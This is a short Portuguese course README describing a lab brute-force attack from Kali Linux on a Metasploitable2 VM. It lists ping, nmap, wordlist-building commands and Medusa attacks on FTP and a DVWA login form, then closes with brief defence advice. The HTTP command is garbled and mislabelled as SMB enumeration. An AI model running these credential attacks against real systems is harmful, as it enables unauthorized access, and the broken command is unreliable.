# Projeto-de-ataque-de-Brute-Force-com-Medusa-e-Kali-Linux-DIO-santander

Ataque feito em ambiente controlado e para fins educativos.

Utilizando o Kali Linux na VM simulei um ataque no Metasploitable2 com foco no Ftp, tendo como objetivo  verificar vulnerabilidades. Seguem abaixo a sequência de comandos utilizados para realizar o ataque simulado através do Medusa:
  Kali Linux Comandos            
  ping -c 3 192.168.56.101     
Verifica se a VM's se comunicam

  nmap -sV -p 21,22,80,445,139 192.168.56.101
Escanea as portas  citadas e verifica se tem uma aberta e vulnerável.

 ftp 192.168.56.101
Tenta conexão com a máquina a ser invadida
 

Criando usuários e senhas comuns em diferentes arquivos

echo -e "user\nmsfadmin\nadmin\nroot" > users.txt                         
Cria os usuários

echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
cria as senhas

Realizando o ataque:
medusa -h 192.168.56.101 -U users.txt -p pass.txt -M ftp -t 6


Enumeração SMB e Password Spraying
medusa -h 192.168.56.101 -U users.txt -p pass.txt -M http \ -m PAGE:'\dvwa\login.php' \ -m FORM: 'username=^USER^&passsword=
^&Login=Login' \ -m 'FAIL=Login failed' -t 6

Fim do ataque


Como combater?
para combater e previnir esse tipo de ataque deve se restringir os usuários com permissão, configurando listas de controle de acesso, aplicar senhas fortes ou usar chaves SSH que é criptografada.
                                                            
